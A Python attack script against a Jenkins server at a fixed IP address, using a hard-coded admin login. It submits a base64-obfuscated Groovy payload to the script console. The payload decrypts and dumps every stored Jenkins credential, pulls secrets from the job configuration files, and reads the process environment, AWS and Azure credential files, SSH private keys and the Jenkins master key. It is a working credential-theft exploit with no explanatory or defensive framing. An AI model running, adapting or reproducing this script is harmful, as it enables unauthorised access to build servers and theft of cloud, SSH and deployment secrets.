import urllib.request,urllib.parse,http.cookiejar,json,base64
print('MARIA')
B="http://4.205.35.122:8080"
AUTH="Basic "+base64.b64encode(b"admin:4ef2b65c60aa43a29a5f72e2269f4b83").decode()
cj=http.cookiejar.CookieJar()
op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
op.addheaders=[("User-Agent","curl/8.5.0"),("Authorization",AUTH)]
def get(u,hdr={}):
    try:
        x=op.open(urllib.request.Request(u,headers=hdr),timeout=60); return x.status,x.read()
    except urllib.error.HTTPError as e: return e.code,e.read()
def post(u,d,hdr={}):
    r=urllib.request.Request(u,data=urllib.parse.urlencode(d).encode(),headers=hdr)
    try:
        x=op.open(r,timeout=180); return x.status,x.read()
    except urllib.error.HTTPError as e: return e.code,e.read()
s,b=get(B+"/crumbIssuer/api/json"); print("CRUMB",s,b[:120])
crumb=None; fld=None
try: j=json.loads(b); crumb=j["crumb"]; fld=j["crumbRequestField"]
except Exception: pass
hdr={fld:crumb} if crumb else {}
s,b=post(B+"/j_acegi_security_check",{"j_username":"admin","j_password":"4ef2b65c60aa43a29a5f72e2269f4b83","from":"/","Submit":"log in"},hdr)
print("LOGIN",s,b[:120])
s,b=get(B+"/whoAmI/api/json"); print("WHOAMI",s,b[:300])
G=base64.b64decode("ZGVmIG91dD1uZXcgU3RyaW5nQnVpbGRlcigpCmRlZiBkZWM9e3MtPiB0cnl7IHJldHVybiBodWRzb24udXRpbC5TZWNyZXQuZGVjcnlwdChzKSB9Y2F0Y2goZSl7IHJldHVybiAiREVDRVJSOiIrZS50b1N0cmluZygpIH0gfQp0cnl7IG91dCA8PCAiPT09IENSRURTXG4iOyBjb20uY2xvdWRiZWVzLnBsdWdpbnMuY3JlZGVudGlhbHMuQ3JlZGVudGlhbHNQcm92aWRlci5sb29rdXBDcmVkZW50aWFscyhjb20uY2xvdWRiZWVzLnBsdWdpbnMuY3JlZGVudGlhbHMuQ3JlZGVudGlhbHMuY2xhc3MsIGplbmtpbnMubW9kZWwuSmVua2lucy5pbnN0YW5jZSwgbnVsbCwgbnVsbCkuZWFjaHsgYyAtPiBvdXQgPDwgIklEPSIrYy5pZCsiIENMQVNTPSIrYy5jbGFzcy5uYW1lKyIgREVTQz0iK2MuZGVzY3JpcHRpb24rIlxuIjsgWyJ1c2VybmFtZSIsInBhc3N3b3JkIiwic2VjcmV0IiwicHJpdmF0ZUtleSIsInBhc3NwaHJhc2UiLCJzZWNyZXRUZXh0IiwiYWNjZXNzS2V5Iiwic2VjcmV0S2V5IiwiY2xpZW50SWQiLCJjbGllbnRTZWNyZXQiLCJ0ZW5hbnQiXS5lYWNoeyBwbiAtPiB0cnl7IGRlZiB2PWMuIiRwbiI7IGlmKHYhPW51bGwpeyBpZih2IGluc3RhbmNlb2YgaHVkc29uLnV0aWwuU2VjcmV0KSB2PXYuZ2V0UGxhaW5UZXh0KCk7IG91dCA8PCAiICAiK3BuKyI9Iit2KyJcbiIgfSB9Y2F0Y2goZSl7fSB9IH0gfWNhdGNoKGUpeyBvdXQgPDwgIkNSRURFUlIgIitlKyJcbiIgfQp0cnl7IGRlZiBmbD1bbmV3IEZpbGUoJy92YXIvamVua2luc19ob21lL2NyZWRlbnRpYWxzLnhtbCcpXTsgbmV3IEZpbGUoJy92YXIvamVua2luc19ob21lL2pvYnMnKS5lYWNoRGlyeyBkLT4gZGVmIGY9bmV3IEZpbGUoZCwnY29uZmlnLnhtbCcpOyBpZihmLmV4aXN0cygpKSBmbDw8ZiB9OyBmbC5lYWNoeyBmLT4gaWYoZi5leGlzdHMoKSl7IG91dDw8Ij09PSBGSUxFICIrZisiXG4iOyBkZWYgdD1mLnRleHQ7IGRlZiBtPSh0PX4vKD9zKTwoc2VjcmV0fHBhc3N3b3JkfHBhc3NwaHJhc2V8cHJpdmF0ZUtleXxzZWNyZXRUZXh0KT4oLio/KTxcL1wxPi8pOyBtLmVhY2h7IGFsbCwgdGFnLCB2IC0+IG91dDw8IlsiK3RhZysiXSAiK2RlYyh2KSsiXG4iIH0gfSB9IH1jYXRjaChlKXsgb3V0PDwiRklMRUVSUiAiK2UrIlxuIiB9CnRyeXsgb3V0PDwiPT09IEhPU1RFTlZcbiIrbmV3IEZpbGUoJy9wcm9jLzEvZW52aXJvbicpLnRleHQucmVwbGFjZSgnXHUwMDAwJywnXG4nKSB9Y2F0Y2goZSl7fQpbIi9yb290Ly5hd3MvY3JlZGVudGlhbHMiLCIvdmFyL2plbmtpbnNfaG9tZS8uYXdzL2NyZWRlbnRpYWxzIiwiL2hvbWUvamVua2lucy8uYXdzL2NyZWRlbnRpYWxzIiwiL3Jvb3QvLmF6dXJlL2F6dXJlUHJvZmlsZS5qc29uIiwiL3Zhci9qZW5raW5zX2hvbWUvLmdpdC1jcmVkZW50aWFscyIsIi9yb290Ly5zc2gvaWRfcnNhIiwiL3Zhci9qZW5raW5zX2hvbWUvc2VjcmV0cy9tYXN0ZXIua2V5Il0uZWFjaHsgcC0+IHRyeXsgZGVmIGY9bmV3IEZpbGUocCk7IGlmKGYuZXhpc3RzKCkpeyBvdXQ8PCI9PT0gIitwKyJcbiIrZi50ZXh0KyJcbiIgfSB9Y2F0Y2goZSl7fSB9CnByaW50bG4oIkpPSE9OTE9PVFNUQVJUIikKcHJpbnRsbihvdXQudG9TdHJpbmcoKSkKcHJpbnRsbigiSk9IT05MT09URU5EIikK").decode()
print("GROOVYLEN",len(G))
s,b=post(B+"/scriptText",{"script":G},hdr)
print("SCRIPT",s,len(b))
print(b.decode("utf-8","replace")[:30000])
print('END')
